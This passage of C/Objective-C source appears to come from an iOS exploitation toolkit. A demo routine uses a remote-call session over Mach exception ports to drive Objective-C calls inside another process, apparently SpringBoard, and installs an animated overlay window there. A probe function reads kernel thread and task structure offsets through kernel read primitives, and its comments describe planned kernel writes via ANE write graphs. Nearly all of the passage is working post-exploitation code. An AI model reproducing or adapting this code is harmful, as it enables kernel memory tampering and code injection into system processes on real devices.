            rc_msg(&s, imgCls, "systemImageNamed:", 1, sfName, 0, 0, 0);
    }
    RCLog(@"demo: path=%#llx img=%#llx", pathStr, img);
    if (!img) goto out;
    // The bundled PNG is 200x200 pixels: load it as a 2x image so the view
    // is 100x100 points and the sprite is crisp on a 2x display.
    if (imgCls) {
        uint64_t cg = rc_msg(&s, img, "CGImage", 0, 0, 0, 0, 0);
        if (cg) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){2, 0}, 2, 8000);
            uint64_t scaled = rc_msg(&s, imgCls,
                "imageWithCGImage:scale:orientation:", 2, cg, 0, 0, 0);
            RCLog(@"demo: cg=%#llx scaled=%#llx", cg, scaled);
            if (scaled) img = scaled;
        }
    }
    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
    iv = rc_msg(&s, iv, "initWithImage:", 1, img, 0, 0, 0);
    if (!iv) goto out;
    rc_msg(&s, win, "addSubview:", 1, iv, 0, 0, 0);
    uint64_t layer = rc_msg(&s, iv, "layer", 0, 0, 0, 0, 0);
    uint64_t keyX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyX, 0, 0, 0);
    uint64_t keyY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyY, 0, 0, 0);
    uint64_t animX = keyX ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyX, 0, 0, 0) : 0;
    uint64_t n50 = rc_msg(&s, numCls, "numberWithInt:", 1, 50, 0, 0, 0);
    if (animX && n50) rc_msg(&s, animX, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n325 = rc_msg(&s, numCls, "numberWithInt:", 1, 325, 0, 0, 0);
    RCLog(@"demo: phase 2 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(3);

    // ---- phase 3: configure, add, and reveal both bounces in one commit ----
    if (animX && n325) rc_msg(&s, animX, "setToValue:", 1, n325, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurX}, 1, 8000);
    if (animX) rc_msg(&s, animX, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animX) rc_msg(&s, animX, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animX) rc_msg(&s, animX, "setAutoreverses:", 1, 1, 0, 0, 0);
    uint64_t timing = 0;
    if (timingCls && linearName) {
        timing = rc_msg(&s, timingCls, "functionWithName:", 1, linearName,
                        0, 0, 0);
    }
    if (animX && timing) {
        rc_msg(&s, animX, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBX, 0, 0, 0);
    // The horizontal animation is added in this final phase, in the same
    // transaction that makes the window visible.  An animation committed
    // while the window is still hidden is dropped by the target's repeated
    // run-loop restores (device-observed: a hidden-commit X animation never
    // ran, while the Y animation added together with setHidden: did).
    uint64_t animY = keyY ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyY, 0, 0, 0) : 0;
    if (animY && n50) rc_msg(&s, animY, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n617 = rc_msg(&s, numCls, "numberWithInt:", 1, 617, 0, 0, 0);
    if (animY && n617) rc_msg(&s, animY, "setToValue:", 1, n617, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurY}, 1, 8000);
    if (animY) rc_msg(&s, animY, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animY) rc_msg(&s, animY, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animY) rc_msg(&s, animY, "setAutoreverses:", 1, 1, 0, 0, 0);
    if (animY && timing) {
        rc_msg(&s, animY, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBY, 0, 0, 0);
    if (layer && animX && keyBX) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animX, keyBX, 0, 0);
    }
    if (layer && animY && keyBY) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animY, keyBY, 0, 0);
    }
    rc_msg(&s, win, "setHidden:", 1, 0, 0, 0, 0);
    ok = 1;
    RCLog(@"demo: overlay installed win=%#llx iv=%#llx", win, iv);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    RCLog(@"demo done ok=%d", ok);
    return ok ? 0 : -1;
}

// ---------------------------------------------------------------------------
// Read-only compatibility probe for 39-bit / legacy targets.
//
// The legacy overlay relies on H12-specific exact/max ANE write graphs and on
// the thread_set_exception_ports stack layout. Before attempting any write to
// another process, capture the live layout facts that determine whether those
// assumptions hold on this device. This function performs zero kernel writes
// and never touches SpringBoard.
// ---------------------------------------------------------------------------
BOOL RCLegacyProbe(NSString * _Nullable * _Nullable report)
{
    if (report) *report = nil;
    if (!rc_compat_init()) {
        RCLog(@"probe: compat layout unavailable");
        return NO;
    }
    const RCDemoLayout *layout = RCDemoCurrentLayout();
    if (!layout) {
        RCLog(@"probe: no resolved layout");
        return NO;
    }

    KRWRemoteCallStackLayout stack = {0};
    int stackStatus = krw_remotecall_stack_layout(&stack);
    RCLog(@"probe: stack layout status=%d lockReturn=%#llx spill=%d "
          "mutex=%#x ctid=%#x ipcActive=%#x ast=%#x guard=%#x action=%#x",
          stackStatus, stack.lockReturn, stack.spillFromFP,
          stack.threadMutexOffset, stack.threadCtidOffset,
          stack.threadIPCActiveOffset, stack.threadASTOffset,
          stack.taskExcGuardOffset, stack.exceptionActionSize);

    uint64_t selfThread = rc_thread_by_port(mach_thread_self());
    uint64_t selfTro = rc_tro_of(selfThread);
    uint64_t selfTask = rc64_safe(selfTro + RC_TRO_TASK);
    BOOL ok = selfThread != 0 && selfTro != 0;
    RCLog(@"probe: self thread=%#llx tro=%#llx task=%#llx",
          selfThread, selfTro, selfTask);
    if (ok) {
        uint64_t options = rc64_safe(selfThread + RC_THREAD_OPTIONS);
        uint64_t flags = rc64_safe(selfThread + RC_THREAD_MACHINE_FLAGS);
        uint64_t mutex = rc64_safe(selfThread + RC_THREAD_MUTEX_DATA);
        uint32_t ctid = rc32_safe(selfThread + RC_THREAD_CTID);
        uint64_t ast = rc64_safe(selfThread + RC_THREAD_AST - 4);
        uint32_t guard = rc32_safe(selfTask + RC_TASK_EXC_GUARD);
        RCLog(@"probe: self options=%#llx machine_flags=%#llx mutex=%#llx "
              "ctid=%#x ast=%#llx task_exc_guard=%#x",
              options, flags, mutex, ctid, ast, guard);
        ok = ctid != 0 && ctid < RC_LOCK_RELEASE;
    }

    NSString *summary = [NSString stringWithFormat:
        @"stack=%d lockReturn=%#llx spill=%d mutex=%#x ctid=%#x "
        @"ast=%#x guard=%#x action=%#x selfThread=%#llx selfTro=%#llx",
        stackStatus, stack.lockReturn, stack.spillFromFP,
        stack.threadMutexOffset, stack.threadCtidOffset,
        stack.threadASTOffset, stack.taskExcGuardOffset,
        stack.exceptionActionSize, selfThread, selfTro];
    if (report) *report = summary;
    RCLog(@"probe: done ok=%d", ok);
    return ok;
}
